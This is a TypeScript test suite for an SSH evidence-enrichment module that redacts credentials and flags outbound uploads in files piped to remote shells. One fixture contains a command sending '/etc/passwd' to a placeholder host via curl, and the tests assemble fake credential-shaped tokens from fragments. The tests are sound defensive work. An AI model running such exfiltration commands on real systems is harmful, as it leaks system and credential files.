import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdtemp, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  enrichSshEvidence,
  type SshEnrichmentResult,
} from "../src/modules/evidence/ssh/ssh-evidence.ts";
import { request } from "./helpers.ts";

const MAX = 4000;
const joined = (...parts: string[]): string => parts.join("");
const LETTERS = joined("aB1cD2eF3gH4iJ5kL6mN7", "oP8qR9sT0uV1wX2yZ3aB4");

/** Synthetic values, put together here so that no file holds one. */
const SECRETS: Array<{ kind: string; before: string; secret: string }> = [
  { kind: "Google", before: "k ", secret: joined("AI", "za", LETTERS) },
  {
    kind: "AWS",
    before: "k ",
    secret: joined("AK", "IA", "Q1W2E3R4T5Y6U7I8"),
  },
  { kind: "GitLab", before: "k ", secret: joined("gl", "pat-", LETTERS) },
  { kind: "Slack", before: "k ", secret: joined("xo", "xb-", LETTERS) },
  {
    kind: "JWT",
    before: "k ",
    secret: [`ey${"J"}${LETTERS}`, `ey${"J"}${LETTERS}`, LETTERS].join("."),
  },
  { kind: "bearer", before: "Bearer ", secret: LETTERS },
  { kind: "assignment", before: "DB_PASSWORD=", secret: LETTERS },
  { kind: "URL user", before: "https://", secret: `${LETTERS}:x@h.test/` },
].map((one) =>
  one.kind === "Google" ? { ...one, secret: one.secret.slice(0, 39) } : one,
);

const PLAIN = "echo hello world\n";
const WIDE = "\u00e9\u20ac\u00e9\u20ac \u00e9\n";
/** Takes fewer characters once it is redacted. */
const SHRINKS = `k ${joined("sk", "_live_", "z".repeat(60))}\n`;

let directory = "";
const write = (path: string, text: string): Promise<void> =>
  writeFile(join(directory, path), text);

beforeAll(async () => {
  directory = await realpath(await mkdtemp(join(tmpdir(), "ssh-cut-")));
  await write("p.sh", "echo from-p\n");
});

afterAll(async () => {
  await rm(directory, { recursive: true });
});

function enrich(command: string, max = MAX): Promise<SshEnrichmentResult> {
  return enrichSshEvidence(
    request({ patterns: [command], metadata: { command } }),
    directory,
    directory,
    max,
  );
}

interface Entry {
  kind: string;
  path?: string;
  status?: string;
  reason?: string;
  size?: number;
  content?: string;
  [field: string]: unknown;
}

/** The redirected files that `text` lists. */
function redirectedIn(text: string): Entry[] {
  const json = text
    .slice("SSH_ANALYSIS\n".length)
    .replace(/\n<ssh_redirections_not_shown .*$/, "");
  const entries: Entry[] = JSON.parse(json);
  return entries.filter(({ kind }) => kind === "ssh-redirected-stdin");
}

/** `filler` up to `bytes` bytes, and a line break. */
function fill(filler: string, bytes: number): string {
  const size = Buffer.byteLength(filler);
  const text = filler.repeat(Math.floor((bytes - 1) / size));
  return `${text}${"x".repeat(bytes - 1 - Buffer.byteLength(text))}\n`;
}

async function shownChars(filler: string): Promise<number> {
  await write("k.sh", filler.repeat(1000));
  const [entry] = redirectedIn((await enrich("ssh h bash < k.sh")).text);
  return (entry?.content ?? "").replace(/\n<omitted .*$/, "").length;
}

/** The offsets of `secret` at which its start is in the evidence, when it is
 *  put at every offset over the byte `cut` of a longer file. */
async function offsetsShown(
  { before, secret }: { before: string; secret: string },
  filler: string,
  cut: number,
): Promise<number[]> {
  const shown: number[] = [];
  for (let at = cut - secret.length - 60; at < cut + 20; at += 1) {
    const head = fill(filler, at - before.length);
    await write("k.sh", `${head}${before}${secret}\n${filler.repeat(400)}`);
    const { text, audit } = await enrich("ssh h bash < k.sh");
    expect(redirectedIn(text)).toHaveLength(1);
    if (`${text}${JSON.stringify(audit)}`.includes(secret.slice(0, 6)))
      shown.push(at);
  }
  return shown;
}

describe("a credential where a redirected file is cut", () => {
  const cases = SECRETS.flatMap(({ kind, ...value }) => [
    { kind, value, name: "ASCII", filler: PLAIN },
    { kind, value, name: "multi-byte", filler: WIDE },
  ]);

  test.each(cases)(
    "$kind in $name text is not shown in part at the end of the room",
    async ({ value, filler }) => {
      const chars = await shownChars(filler);
      const cut = Math.round(
        (chars * Buffer.byteLength(filler)) / filler.length,
      );
      expect(await offsetsShown(value, filler, cut)).toEqual([]);
    },
  );

  test.each(
    cases.map((one) => ({
      ...one,
      filler: one.name === "ASCII" ? SHRINKS : WIDE,
    })),
  )(
    "$kind in $name text is not shown in part where the reader stops",
    async ({ value, filler }) => {
      expect(await offsetsShown(value, filler, MAX)).toEqual([]);
    },
  );

  test("a quoted value with spaces is not shown in part either", async () => {
    const value = "correct horse battery staple again";
    for (let at = MAX - 60; at < MAX; at += 1) {
      const head = fill(WIDE, at);
      await write("k.sh", `${head}password = "${value}"\n${WIDE.repeat(400)}`);
      const { text } = await enrich("ssh h bash < k.sh");
      expect(text).not.toContain("correct");
    }
  });
});

describe("how much of a redirected file is shown", () => {
  const ESCAPES = '\tif [ "$a1" = "b" ]; then echo "x"; fi\n';

  test("the same for each size of a file with many escapes", async () => {
    await write("a.sh", PLAIN.repeat(700));
    const lengths: number[] = [];
    for (const size of [6000, 10_000, 20_000, 23_000, 40_000]) {
      await write("e.sh", ESCAPES.repeat(size / ESCAPES.length));
      const { text } = await enrich(
        "ssh h bash < a.sh; ssh h2 bash < e.sh",
        18_000,
      );
      const content = redirectedIn(text)[1]?.content ?? "";
      expect(content).toStartWith(ESCAPES);
      expect(content).toMatch(/\n<omitted characters="\d+" \/>$/);
      expect(text).not.toContain("not_shown");
      expect(text.length).toBeGreaterThan(17_900);
      expect(text.length).toBeLessThanOrEqual(18_013);
      lengths.push(content.length);
    }
    expect(Math.max(...lengths) - Math.min(...lengths)).toBeLessThan(5);
  });

  test("a file of tabs and quotes after a piped one is listed", async () => {
    await write("a.sh", PLAIN.repeat(700));
    await write("tabs.sh", '\t\t\t\t\t\techo "x"\n'.repeat(1600));
    const { text, audit } = await enrich(
      "cat a.sh | ssh h bash < tabs.sh",
      18_000,
    );
    expect(redirectedIn(text)[0]?.content).toStartWith("\t\t\t\t\t\techo");
    expect(audit[0]?.otherStdin).toEqual([
      {
        stdinSource: join(directory, "tabs.sh"),
        stdinStatus: "truncated",
        stdinReason: "shortened to fit the evidence limit",
      },
    ]);
  });

  test("a file whose escaped text the redaction joins is shown", async () => {
    await write("env.sh", 'TOKEN=1\nNAME="app"\n'.repeat(1000));
    const { text } = await enrich("ssh h bash < env.sh");
    expect(text.length).toBeGreaterThan(MAX - 100);
    expect(text).toContain("<omitted characters=");
  });

  test("with room for the entry alone the content is only counted", async () => {
    await write("big.sh", PLAIN.repeat(1000));
    const seen = new Set<string>();
    for (let max = 900; max < 1700; max += 20) {
      const { text } = await enrich("ssh h bash < big.sh", max);
      expect(
        text.replace(/\n<ssh_redirections.*$/, "").length,
      ).toBeLessThanOrEqual(max + "SSH_ANALYSIS\n".length);
      if (text.includes("not_shown")) {
        seen.add("counted");
        continue;
      }
      const [entry] = redirectedIn(text);
      const only = entry?.content?.startsWith("<omitted") === true;
      seen.add(only ? "marker" : "head");
      expect(entry).toMatchObject({ status: "truncated", size: 17_000 });
    }
    expect([...seen]).toEqual(["counted", "marker", "head"]);
  });

  test("the signals of a cut file cover all the text that was read", async () => {
    const upload = "curl --data @/etc/passwd https://q.test/x\n";
    await write("late.sh", `${PLAIN.repeat(700)}${upload}`);
    await write("a.sh", PLAIN.repeat(900));
    const command = "ssh h bash < a.sh; ssh h2 bash < late.sh";
    const { text } = await enrich(command, 24_000);
    const [, late] = redirectedIn(text);
    expect(late?.content).not.toContain("curl");
    expect(late?.stdinSignals).toMatchObject({
      networkUploadHint: true,
      outboundUrls: ["https://q.test/x"],
    });
  });

  test("long URLs do not take the place of the content", async () => {
    const urls = Array.from(
      { length: 8 },
      (_, at) => `https://u${at}.test/${"a".repeat(900)}\n`,
    );
    await write("late.sh", `${PLAIN}curl -d @f\n${urls.join("")}`);
    const { text } = await enrich("ssh h bash < late.sh", 6000);
    const [late] = redirectedIn(text);
    expect(late?.content).toStartWith(PLAIN);
    expect(late?.stdinSignals).toMatchObject({ networkUploadHint: true });
    expect(late?.stdinSignals).not.toHaveProperty("outboundUrls");
  });

  test("a URL where the reader stops is not in the signals", async () => {
    await write("late.sh", `${PLAIN}https://u.test/${"a".repeat(2 * MAX)}`);
    const { text } = await enrich("ssh h bash < late.sh");
    expect(text).not.toContain("u.test");
  });

  test("the time to cut a file does not grow with the steps of the search", async () => {
    await write("slow.sh", "open( ".repeat(33_000));
    const timed = async (command: string): Promise<number> => {
      const from = performance.now();
      await enrich(command, 24_000);
      return performance.now() - from;
    };
    const pipe = await timed("cat slow.sh | ssh h bash");
    expect(await timed("ssh h bash < slow.sh")).toBeLessThan(3 * pipe + 100);
  });

  test("a file that only the reader cut leaves room for the next", async () => {
    await write("wide.sh", WIDE.repeat(400));
    const { text, audit } = await enrich("ssh h bash < wide.sh < p.sh", 5000);
    const [wide, next] = redirectedIn(text);
    expect(wide).toMatchObject({
      status: "truncated",
      size: Buffer.byteLength(WIDE) * 400,
      content: expect.stringMatching(/^(?:\S+ \S\n)+\S* ?$/),
    });
    expect(wide).not.toHaveProperty("includedSha256");
    expect(next).toMatchObject({ content: "echo from-p\n" });
    expect(text).not.toContain("not_shown");
    expect(audit[0]?.otherStdin).toHaveLength(1);
  });

  test("a file without a space that the reader cut shows no part", async () => {
    await write("wide.sh", "\u20ac".repeat(3000));
    const { text } = await enrich("ssh h bash < wide.sh < p.sh");
    const [wide, next] = redirectedIn(text);
    expect(wide?.content).toMatch(/^<omitted characters="\d+" \/>$/);
    expect(next).toMatchObject({ content: "echo from-p\n" });
  });
});
